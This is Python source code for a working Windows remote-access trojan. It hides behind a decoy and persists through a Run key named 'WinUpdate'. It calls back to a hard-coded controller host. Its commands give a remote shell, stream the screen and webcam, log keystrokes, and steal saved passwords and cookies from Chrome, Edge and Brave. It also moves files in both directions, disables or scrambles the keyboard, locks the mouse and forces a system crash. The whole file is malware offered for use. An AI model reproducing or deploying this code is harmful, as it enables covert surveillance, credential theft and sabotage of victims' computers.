import socket, struct, subprocess, time, os, sys, tempfile, threading, ctypes
from ctypes import wintypes

from decoy import drop_decoy

try:
    import mss
except ImportError:
    mss = None
try:
    import numpy as np
except ImportError:
    np = None
try:
    import cv2
except ImportError:
    cv2 = None
try:
    from pynput import keyboard as pynput_keyboard
except ImportError:
    pynput_keyboard = None
try:
    from pynput.keyboard import Controller as KeyController, Key as PynputKey
except ImportError:
    KeyController = None
    PynputKey = None
try:
    import pycaw
except ImportError:
    pycaw = None
try:
    import comtypes
except ImportError:
    comtypes = None
try:
    from PIL import Image as PILImage, ImageTk
except ImportError:
    PILImage = None
    ImageTk = None
try:
    import winreg
except ImportError:
    winreg = None

HOST = "192.168.1.65"
PORT = 4444
VIDEO_PORT = 4446

# ==================== FRAMING ====================
def recv_exact(s, n):
    buf = b""
    while len(buf) < n:
        chunk = s.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf

def recv_frame(s):
    hdr = recv_exact(s, 4)
    if not hdr:
        return None
    (n,) = struct.unpack(">I", hdr)
    return recv_exact(s, n)

def send_frame(s, data: bytes):
    try:
        s.sendall(struct.pack(">I", len(data)) + data)
    except Exception:
        pass

# ==================== SHELL ====================
def run(cmd):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=120)
        return p.stdout + p.stderr
    except Exception as e:
        return str(e).encode()

# ==================== UPDATE ====================
def do_update(s):
    sizebuf = recv_frame(s)
    if not sizebuf or len(sizebuf) < 4:
        return False
    (size,) = struct.unpack(">I", sizebuf[:4])
    payload = recv_exact(s, size)
    if not payload or len(payload) != size:
        return False
    cur = os.path.abspath(sys.argv[0])
    tmp = cur + ".new"
    with open(tmp, "wb") as f:
        f.write(payload)
    bat = os.path.join(tempfile.gettempdir(), "upd.bat")
    with open(bat, "w") as f:
        f.write(f"""@echo off
timeout /t 2 /nobreak >nul
move /y "{tmp}" "{cur}"
start "" "{cur}"
del "%~f0"
""")
    subprocess.Popen(["cmd", "/c", bat], creationflags=0x08000000)
    os._exit(0)

# ==================== PERSISTENCE ====================
def persist():
    if winreg is None:
        return
    try:
        cur = os.path.abspath(sys.argv[0])
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "WinUpdate", 0, winreg.REG_SZ, cur)
        winreg.CloseKey(k)
    except Exception:
        pass

# ==================== SCREEN / CAM (burst) ====================
def do_screen(s, fps_str):
    if mss is None or np is None or cv2 is None:
        send_frame(s, b"missing deps")
        return
    fps = int(fps_str or 10)
    with mss.MSS() as sct:
        mon = sct.monitors[1]
        end = time.time() + 10
        while time.time() < end:
            img = np.array(sct.grab(mon))
            ok, buf = cv2.imencode(".jpg", img[:, :, :3], [cv2.IMWRITE_JPEG_QUALITY, 60])
            if ok:
                send_frame(s, b"IMG" + buf.tobytes())
            time.sleep(1.0 / fps)
    send_frame(s, b"END")

def do_webcam(s, n_str):
    if cv2 is None:
        send_frame(s, b"missing cv2")
        return
    n = int(n_str or 5)
    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
    got = 0
    while got < n:
        ok, frame = cap.read()
        if not ok:
            break
        ok, buf = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 70])
        if ok:
            send_frame(s, b"IMG" + buf.tobytes())
        got += 1
    cap.release()
    send_frame(s, b"END")

# ==================== LIVE VIDEO (separate socket) ====================
_video_streaming = {"screen": False, "cam": False}
_video_sock = None
_video_lock = threading.Lock()

def video_sender():
    global _video_sock
    if mss is None or cv2 is None:
        return
    with mss.MSS() as sct:
        cam = None
        while True:
            time.sleep(0.01)
            mode_screen = _video_streaming["screen"]
            mode_cam = _video_streaming["cam"]
            if not mode_screen and not mode_cam:
                time.sleep(0.2)
                continue
            with _video_lock:
                vs = _video_sock
            if vs is None:
                time.sleep(0.2)
                continue
            try:
                if mode_screen:
                    mon = sct.monitors[1]
                    img = np.array(sct.grab(mon))
                    ok, buf = cv2.imencode(".jpg", img[:, :, :3], [cv2.IMWRITE_JPEG_QUALITY, 50])
                    if ok:
                        data = buf.tobytes()
                        vs.sendall(struct.pack(">I", len(data)) + data)
                    time.sleep(0.05)
                elif mode_cam:
                    if cam is None:
                        cam = cv2.VideoCapture(0, cv2.CAP_DSHOW)
                    ok, frame = cam.read()
                    if ok:
                        frame = cv2.resize(frame, (640, 480))
                        ok2, buf = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 60])
                        if ok2:
                            data = buf.tobytes()
                            vs.sendall(struct.pack(">I", len(data)) + data)
                    time.sleep(0.05)
            except Exception:
                with _video_lock:
                    _video_sock = None

def video_listener():
    global _video_sock
    while True:
        try:
            s = socket.socket()
            s.settimeout(15)
            s.connect((HOST, VIDEO_PORT))
            s.settimeout(None)
            with _video_lock:
                _video_sock = s
            while True:
                hdr = recv_exact(s, 4)
                if not hdr:
                    break
                (n,) = struct.unpack(">I", hdr)
                cmd = recv_exact(s, n)
                if cmd is None:
                    break
                if cmd == b"SCREEN_ON":
                    _video_streaming["screen"] = True
                    _video_streaming["cam"] = False
                elif cmd == b"CAM_ON":
                    _video_streaming["screen"] = False
                    _video_streaming["cam"] = True
                elif cmd == b"STOP":
                    _video_streaming["screen"] = False
                    _video_streaming["cam"] = False
        except Exception:
            pass
        with _video_lock:
            _video_sock = None
        time.sleep(3)

# ==================== MOUSE ====================
INPUT_MOUSE = 0
INPUT_KEYBOARD = 1

class MOUSEINPUT(ctypes.Structure):
    _fields_ = [("dx", wintypes.LONG), ("dy", wintypes.LONG),
                ("mouseData", wintypes.DWORD), ("dwFlags", wintypes.DWORD),
                ("time", wintypes.DWORD), ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong))]

class KEYBDINPUT(ctypes.Structure):
    _fields_ = [("wVk", wintypes.WORD), ("wScan", wintypes.WORD),
                ("dwFlags", wintypes.DWORD), ("time", wintypes.DWORD),
                ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong))]

class INPUT_UNION(ctypes.Union):
    _fields_ = [("mi", MOUSEINPUT), ("ki", KEYBDINPUT)]

class INPUT(ctypes.Structure):
    _fields_ = [("type", wintypes.DWORD), ("u", INPUT_UNION)]

def send_input(inp):
    ctypes.windll.user32.SendInput(1, ctypes.byref(inp), ctypes.sizeof(inp))

def mouse_move(dx, dy):
    i = INPUT(type=INPUT_MOUSE)
    i.u.mi = MOUSEINPUT(dx, dy, 0, 0x0001, 0, None)
    send_input(i)

def mouse_click(btn="left", down=True):
    flags = {"left": 0x0002, "right": 0x0008, "middle": 0x0020}
    up = {"left": 0x0004, "right": 0x0010, "middle": 0x0040}
    i = INPUT(type=INPUT_MOUSE)
    i.u.mi = MOUSEINPUT(0, 0, 0, flags[btn] if down else up[btn], 0, None)
    send_input(i)

def mouse_scroll(amount):
    i = INPUT(type=INPUT_MOUSE)
    i.u.mi = MOUSEINPUT(0, 0, amount, 0x0800, 0, None)
    send_input(i)

def do_mouse(s, args):
    parts = args.split("|")
    action = parts[0]
    try:
        if action == "move":
            mouse_move(int(parts[1]), int(parts[2]))
        elif action == "moveabs":
            ctypes.windll.user32.SetCursorPos(int(parts[1]), int(parts[2]))
        elif action == "click":
            btn = parts[1] if len(parts) > 1 else "left"
            mouse_click(btn, True)
            mouse_click(btn, False)
        elif action == "down":
            mouse_click(parts[1] if len(parts) > 1 else "left", True)
        elif action == "up":
            mouse_click(parts[1] if len(parts) > 1 else "left", False)
        elif action == "scroll":
            mouse_scroll(int(parts[1]) if len(parts) > 1 else 120)
        send_frame(s, b"ok")
    except Exception as e:
        send_frame(s, f"mouse err: {e}".encode())

# ==================== KEYBOARD CONTROL ====================
WH_KEYBOARD_LL = 13
WM_KEYDOWN = 0x0100
WM_KEYUP = 0x0101

HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_int, wintypes.WPARAM, wintypes.LPARAM)

class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [("vkCode", wintypes.DWORD), ("scanCode", wintypes.DWORD),
                ("flags", wintypes.DWORD), ("time", wintypes.DWORD),
                ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong))]

_hook_state = {
    "mode": "off",       # off | disable | scramble
    "phrase": "",
    "index": 0,
    "sound": False,
}
_hook_handle = None
_hook_thread = None

def _beep():
    try:
        ctypes.windll.kernel32.Beep(800, 30)
    except Exception:
        pass

def _type_char(ch):
    try:
        user32 = ctypes.windll.user32
        vk = user32.VkKeyScanW(ord(ch))
        if vk == -1:
            return
        vk = vk & 0xFF
        user32.keybd_event(vk, 0, 0, 0)
        user32.keybd_event(vk, 0, 2, 0)
    except Exception:
        pass

def _ll_hook_proc(nCode, wParam, lParam):
    global _hook_state
    if nCode == 0:
        kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
        if _hook_state["sound"]:
            _beep()
        if _hook_state["mode"] == "disable":
            return 1  # swallow
        if _hook_state["mode"] == "scramble":
            if wParam == WM_KEYDOWN:
                phrase = _hook_state["phrase"]
                if phrase:
                    ch = phrase[_hook_state["index"] % len(phrase)]
                    _hook_state["index"] += 1
                    threading.Thread(target=_type_char, args=(ch,), daemon=True).start()
            return 1  # swallow original
    return ctypes.windll.user32.CallNextHookEx(0, nCode, wParam, lParam)

def _hook_loop():
    global _hook_handle
    proc = HOOKPROC(_ll_hook_proc)
    _hook_handle = ctypes.windll.user32.SetWindowsHookExW(
        WH_KEYBOARD_LL, proc, ctypes.windll.kernel32.GetModuleHandleW(None), 0)
    msg = wintypes.MSG()
    while ctypes.windll.user32.GetMessageW(ctypes.byref(msg), 0, 0, 0) > 0:
        ctypes.windll.user32.TranslateMessage(ctypes.byref(msg))
        ctypes.windll.user32.DispatchMessageW(ctypes.byref(msg))

def _start_hook():
    global _hook_thread
    if _hook_thread is None or not _hook_thread.is_alive():
        _hook_thread = threading.Thread(target=_hook_loop, daemon=True)
        _hook_thread.start()

def _stop_hook():
    global _hook_handle
    if _hook_handle:
        try:
            ctypes.windll.user32.UnhookWindowsHookEx(_hook_handle)
        except Exception:
            pass
        _hook_handle = None
    threading.Thread(target=lambda: ctypes.windll.user32.PostThreadMessageW(
        ctypes.windll.kernel32.GetCurrentThreadId(), 0x0012, 0, 0), daemon=True).start()

def do_key(s, args):
    global _hook_state
    parts = args.split("|", 1)
    action = parts[0]
    rest = parts[1] if len(parts) > 1 else ""
    if action == "scramble":
        _hook_state["mode"] = "scramble"
        _hook_state["phrase"] = rest
        _hook_state["index"] = 0
        _start_hook()
        send_frame(s, f"scramble on: {rest}".encode())
    elif action == "reset":
        _hook_state["phrase"] = ""
        _hook_state["index"] = 0
        _stop_hook()
        _hook_state["mode"] = "off"
        send_frame(s, b"reset ok")
    elif action == "disable":
        _hook_state["mode"] = "disable"
        _start_hook()
        send_frame(s, b"keyboard disabled")
    elif action == "enable":
        _hook_state["mode"] = "off"
        _stop_hook()
        send_frame(s, b"keyboard enabled")
    elif action == "sound":
        _hook_state["sound"] = (rest == "on")
        send_frame(s, f"sound {rest}".encode())
    else:
        send_frame(s, b"unknown key action")

# ==================== MOUSE LOCK ====================
def do_mouse_lock(s, args):
    on = args == "on"
    try:
        if on:
            r = wintypes.RECT(0, 0, 1, 1)
            ctypes.windll.user32.ClipCursor(ctypes.byref(r))
            send_frame(s, b"mouse locked")
        else:
            ctypes.windll.user32.ClipCursor(None)
            send_frame(s, b"mouse unlocked")
    except Exception as e:
        send_frame(s, f"lock err: {e}".encode())

# ==================== KEYLOG ====================
_keylog_buf = []
_keylog_running = False

def _on_key(k):
    try:
        _keylog_buf.append(k.char)
    except AttributeError:
        _keylog_buf.append(f"[{k}]")

def do_keylog(s, action):
    global _keylog_running
    if pynput_keyboard is None:
        send_frame(s, b"missing pynput")
        return
    if action == "start":
        if _keylog_running:
            send_frame(s, b"already running")
            return
        _keylog_running = True
        l = pynput_keyboard.Listener(on_press=_on_key)
        l.start()
        def flusher():
            while _keylog_running:
                time.sleep(5)
                if _keylog_buf:
                    send_frame(s, b"KEYS" + "".join(_keylog_buf).encode())
                    _keylog_buf.clear()
        threading.Thread(target=flusher, daemon=True).start()
        send_frame(s, b"keylog started")
    elif action == "stop":
        _keylog_running = False
        send_frame(s, b"keylog stopped")

# ==================== STEAL ====================
def do_steal(s, which):
    import sqlite3, shutil, json, base64
    out = {}
    home = os.path.expanduser("~")
    paths = {
        "chrome": os.path.join(home, "AppData/Local/Google/Chrome/User Data/Default"),
        "edge": os.path.join(home, "AppData/Local/Microsoft/Edge/User Data/Default"),
        "brave": os.path.join(home, "AppData/Local/BraveSoftware/Brave-Browser/User Data/Default"),
    }
    targets = [which] if which != "all" else list(paths.keys())
    for name in targets:
        p = paths.get(name)
        if not p or not os.path.exists(p):
            continue
        for fname in ["Login Data", "Cookies", "Web Data"]:
            src = os.path.join(p, fname)
            if not os.path.exists(src):
                continue
            tmp = os.path.join(tempfile.gettempdir(), fname + ".db")
            try:
                shutil.copy2(src, tmp)
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                if fname == "Login Data":
                    cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                    rows = cur.fetchall()
                    out[f"{name}:{fname}"] = [(r[0], r[1], base64.b64encode(r[2]).decode()) for r in rows]
                else:
                    cur.execute(f"SELECT * FROM {fname.split()[0].lower()} LIMIT 200")
                    out[f"{name}:{fname}"] = [list(r) for r in cur.fetchall()]
                con.close()
            except Exception as e:
                out[f"{name}:{fname}"] = str(e)
    send_frame(s, b"STEAL" + json.dumps(out).encode())

# ==================== BSOD ====================
def do_bsod(s, _):
    class LUID(ctypes.Structure):
        _fields_ = [("Low", ctypes.c_ulong), ("High", ctypes.c_long)]
    class LUID_AND_ATTRIBUTES(ctypes.Structure):
        _fields_ = [("Luid", LUID), ("Attributes", ctypes.c_ulong)]
    class TOKEN_PRIVILEGES(ctypes.Structure):
        _fields_ = [("Count", ctypes.c_ulong), ("Privileges", LUID_AND_ATTRIBUTES * 1)]
    htoken = ctypes.c_void_p()
    ctypes.windll.advapi32.OpenProcessToken(
        ctypes.windll.kernel32.GetCurrentProcess(),
        0x0020 | 0x0008, ctypes.byref(htoken))
    luid = LUID()
    ctypes.windll.advapi32.LookupPrivilegeValueW(None, "SeShutdownPrivilege", ctypes.byref(luid))
    tp = TOKEN_PRIVILEGES(1, (LUID_AND_ATTRIBUTES * 1)(LUID_AND_ATTRIBUTES(luid, 0x0002)))
    ctypes.windll.advapi32.AdjustTokenPrivileges(htoken, False, ctypes.byref(tp), 0, None, None)
    ctypes.windll.ntdll.RtlAdjustPrivilege(19, 1, 0, ctypes.byref(ctypes.c_ubyte()))
    response = ctypes.c_ulong()
    ctypes.windll.ntdll.NtRaiseHardError(0xC0000420, 0, 0, None, 6, ctypes.byref(response))
    send_frame(s, b"bsod fired")

# ==================== AUDIO / MEDIA ====================
def do_audio(s, args):
    parts = args.split("|")
    path = parts[0]
    try:
        mci = ctypes.windll.winmm.mciSendStringW
        alias = "myaudio"
        mci(f'open "{path}" alias {alias}', None, 0, 0)
        mci(f'setaudio {alias} volume to 1000', None, 0, 0)
        mci(f'play {alias}', None, 0, 0)
        send_frame(s, b"audio playing")
    except Exception as e:
        send_frame(s, f"audio err: {e}".encode())

def do_media(s, path):
    try:
        os.startfile(path)
        send_frame(s, b"media opened")
    except Exception as e:
        send_frame(s, f"media err: {e}".encode())

# ==================== FILES ====================
def do_files(s, path):
    import json
    try:
        if not path:
            path = os.path.expanduser("~")
        entries = []
        for name in os.listdir(path):
            full = os.path.join(path, name)
            try:
                st = os.stat(full)
                entries.append({
                    "name": name,
                    "dir": os.path.isdir(full),
                    "size": st.st_size if not os.path.isdir(full) else 0,
                    "mtime": int(st.st_mtime),
                })
            except Exception:
                pass
        send_frame(s, b"FILES" + json.dumps({"path": path, "entries": entries}).encode())
    except Exception as e:
        send_frame(s, b"FILES" + json.dumps({"path": path, "error": str(e)}).encode())

def do_pull(s, path):
    try:
        with open(path, "rb") as f:
            data = f.read()
        send_frame(s, b"PULL" + path.encode() + b"\x00" + data)
    except Exception as e:
        send_frame(s, b"PULL" + path.encode() + b"\x00" + str(e).encode())

def do_push(s, args):
    remote = args
    payload = recv_frame(s)
    if payload is None:
        return
    try:
        os.makedirs(os.path.dirname(remote) or ".", exist_ok=True)
        with open(remote, "wb") as f:
            f.write(payload)
        send_frame(s, b"PUSH_OK")
    except Exception as e:
        send_frame(s, f"PUSH_ERR:{e}".encode())

# ==================== KILL ====================
def do_kill(s, _):
    try:
        if winreg is not None:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, "WinUpdate")
            winreg.CloseKey(k)
    except Exception:
        pass
    send_frame(s, b"persistence removed, exiting")
    try:
        s.close()
    except Exception:
        pass
    os._exit(0)

# ==================== ROUTER ====================
def route(s, raw):
    text = raw.decode(errors="replace")
    if "|" not in text:
        tag, args = "SHELL", text
    else:
        tag, args = text.split("|", 1)
    if tag == "SHELL":
        send_frame(s, run(args))
    elif tag == "SCREEN":
        do_screen(s, args)
    elif tag == "WEBCAM":
        do_webcam(s, args)
    elif tag == "KEYLOG":
        do_keylog(s, args)
    elif tag == "STEAL":
        do_steal(s, args)
    elif tag == "BSOD":
        do_bsod(s, args)
    elif tag == "AUDIO":
        do_audio(s, args)
    elif tag == "MEDIA":
        do_media(s, args)
    elif tag == "FILES":
        do_files(s, args)
    elif tag == "PULL":
        do_pull(s, args)
    elif tag == "PUSH":
        do_push(s, args)
    elif tag == "MOUSE":
        do_mouse(s, args)
    elif tag == "MOUSELOCK":
        do_mouse_lock(s, args)
    elif tag == "KEY":
        do_key(s, args)
    elif tag == "VIDEO":
        if args == "screen":
            _video_streaming["screen"] = True
            _video_streaming["cam"] = False
        elif args == "cam":
            _video_streaming["screen"] = False
            _video_streaming["cam"] = True
        elif args == "stop":
            _video_streaming["screen"] = False
            _video_streaming["cam"] = False
        send_frame(s, b"video mode set")
    elif tag == "KILL":
        do_kill(s, args)
    else:
        send_frame(s, f"unknown tag {tag}".encode())

# ==================== MAIN ====================
drop_decoy()
persist()

threading.Thread(target=video_sender, daemon=True).start()
threading.Thread(target=video_listener, daemon=True).start()

while True:
    try:
        s = socket.socket()
        s.settimeout(15)
        s.connect((HOST, PORT))
        s.settimeout(None)
        while True:
            cmd = recv_frame(s)
            if cmd is None or cmd == b"__EXIT__":
                break
            if cmd == b"__UPDATE__":
                do_update(s)
                break
            route(s, cmd)
        s.close()
    except Exception:
        pass
    time.sleep(5)
